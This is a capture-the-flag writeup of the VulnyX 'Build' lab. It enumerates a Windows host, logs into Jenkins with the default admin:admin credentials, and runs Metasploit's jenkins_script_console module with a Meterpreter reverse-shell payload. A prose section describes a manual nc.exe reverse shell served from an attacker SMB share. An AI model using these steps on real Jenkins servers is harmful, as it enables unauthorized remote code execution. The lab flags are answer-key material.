---
title: "VulnyX: Build"
date: 2026-12-08
draft: false
summary: "A VulnyX writeup covering enumeration of a Windows host running Jenkins, exploitation via default credentials and the Jenkins script console, and flag retrieval through a Metasploit meterpreter session."
ShowToc: true
TocOpen: false
cover:
  image: "image.png"
  alt: "VulnyX Build machine"
  relative: true
---

## Machine Information

| Field       | Value                                   |
|-------------|------------------------------------------|
| Platform    | [VulnyX](https://vulnyx.com/)            |
| Machine     | Build                                    |
| OS          | Windows                                  |
| IP Address  | 192.168.100.167                          |
| Difficulty  | Easy                                     |

## Summary

Build is a Windows host running Jenkins on TCP port 8080 alongside Microsoft IIS on port 80. Jenkins is configured with the default `admin:admin` credentials, which grants full access to the dashboard. The Jenkins script console is then abused through the `jenkins_script_console` Metasploit module to obtain a Meterpreter session running as the service account, which is sufficient to read both the user and root (Administrator) flags directly.

![VulnyX machine page](image.png)

## Enumeration

### Host Discovery

The target's IP address was identified on the local network with `arp-scan`.

```text
$ sudo arp-scan --localnet
[sudo] password for kali:
Interface: eth0, type: EN10MB, MAC: 08:00:27:c3:fb:76, IPv4: 192.168.100.101
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
192.168.100.167 08:00:27:d9:d3:ee   PCS Systemtechnik GmbH
```

### Port Scan

An `nmap` service and version scan (`-sCV`) was run against the host.

```text
# Nmap 7.991 scan initiated Thu Dec 10 12:29:43 2026 as: /usr/lib/nmap/nmap --privileged -sCV -oN build.scan 192.168.100.167
Nmap scan report for 192.168.100.167
Host is up (0.00079s latency).
Not shown: 995 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
8080/tcp open  http          Jetty 12.0.19
|_http-title: Site doesn't have a title (text/html;charset=utf-8).
|_http-server-header: Jetty(12.0.19)
| http-robots.txt: 1 disallowed entry
|_/
MAC Address: 08:00:27:D9:D3:EE (Oracle VirtualBox virtual NIC)
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_nbstat: NetBIOS name: BUILD, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:d9:d3:ee (Oracle VirtualBox virtual NIC)
| smb2-time:
|   date: 2026-12-11T03:31:20
|_  start_date: N/A
|_clock-skew: 10h01m19s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu Dec 10 12:30:05 2026 -- 1 IP address (1 host up) scanned in 22.44 seconds
```

### Open Ports

- 80/tcp — HTTP (Microsoft IIS httpd 10.0)
- 135/tcp — MSRPC
- 139/tcp — NetBIOS-SSN
- 445/tcp — Microsoft-DS (SMB)
- 8080/tcp — HTTP (Jetty, hosting Jenkins)

### Web Enumeration

Port 80 served the default Microsoft IIS landing page, with nothing further of interest.

![IIS default page on port 80](image-1.png)

Port 8080 served a Jenkins login page.

![Jenkins login page](image-2.png)

## Exploitation

### Default Credential Login

Jenkins was configured with the default credentials `admin:admin`. Logging in with these granted full access to the Jenkins dashboard.

![Jenkins dashboard after login](image-3.png)

> **What is Jenkins?** Jenkins is an open-source automation server widely used for continuous integration and continuous delivery (CI/CD). It automates building, testing, and deploying applications. Its script execution capability and plugin ecosystem make it a high-value target that can lead to full infrastructure compromise once access is obtained.

### Identifying an Attack Vector

`searchsploit` was used to enumerate known Jenkins vulnerabilities.

```text
$ searchsploit jenkins
--------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                   |  Path
--------------------------------------------------------------------------------- ---------------------------------
CloudBees Jenkins 2.32.1 - Java Deserialization                                  | java/dos/41965.txt
Jenkins - Script-Console Java Execution (Metasploit)                            | multiple/remote/24272.rb
Jenkins - XStream Groovy classpath Deserialization (Metasploit)                 | multiple/remote/43375.rb
Jenkins CI Script Console - Command Execution (Metasploit)                      | multiple/remote/24206.rb
...
--------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```

With authenticated access confirmed, the Jenkins script console provided a direct path to remote code execution. This was exploited with the Metasploit module `exploit/multi/http/jenkins_script_console`, targeting the Windows host with a Meterpreter payload.

```text
use exploit/multi/http/jenkins_script_console
show targets
set target 0
set payload windows/x64/meterpreter/reverse_tcp
set rhosts 192.168.100.167
set rport 8080
set targeturi /
set username admin
set password admin
exploit
```

The exploit completed successfully and returned a Meterpreter session on the target.

## Flag Retrieval

With the Meterpreter session established, the file system was browsed directly — no further privilege escalation was required to reach either flag.

### User Flag

```text
meterpreter > ls
Listing: C:\Users\builder\desktop
=================================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100666/rw-rw-rw-  282   fil   2025-05-31 03:50:07 -0400  desktop.ini
100666/rw-rw-rw-  35    fil   2025-05-31 13:50:18 -0400  user.txt
```

**User flag:** `17a6390c294493b8fc423154791cdd0b`

### Root Flag

```text
meterpreter > ls
Listing: C:\Users\Administrator\Desktop
=======================================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100666/rw-rw-rw-  282   fil   2025-05-31 13:18:14 -0400  desktop.ini
100666/rw-rw-rw-  35    fil   2025-05-31 13:51:59 -0400  root.txt
```

**Root flag:** `927c9a24e72f5d76ffd8bc9c2477d10f`

## Alternative Approach

Rather than automating the exploit through Metasploit, the same foothold can be reached manually from the Jenkins web UI itself. After logging in with `admin:admin`, the built-in **Manage Jenkins → Script Console** lets an authenticated user run arbitrary Groovy code on the server. Serving `nc.exe` from an attacker-controlled SMB share (for example with Impacket's `smbserver`) and triggering it from a one-line Groovy `execute()` call catches a reverse shell directly as `nt authority\system`, skipping Meterpreter entirely. This is a useful path when Metasploit isn't available or when a simpler, more transparent shell is preferred.

## Takeaways

- Default credentials on exposed management interfaces (`admin:admin` on Jenkins) remain one of the most common footholds on CI/CD infrastructure.
- Jenkins's script console executes arbitrary code with the privileges of the Jenkins service, so any account with script console access should be treated as equivalent to code execution on the host — in this case directly as `nt authority\system`, with no further privilege escalation needed.
- Jenkins instances should never be exposed without authentication hardening, network segmentation, and the default admin account disabled or rotated.

## Further Reading

- [VulNyx - Build, by d4t4s3c](https://d4t4s3c.com/writeups/vulnyx/build) — another writeup of this machine, using the Jenkins Script Console directly with a Groovy reverse shell instead of Metasploit.
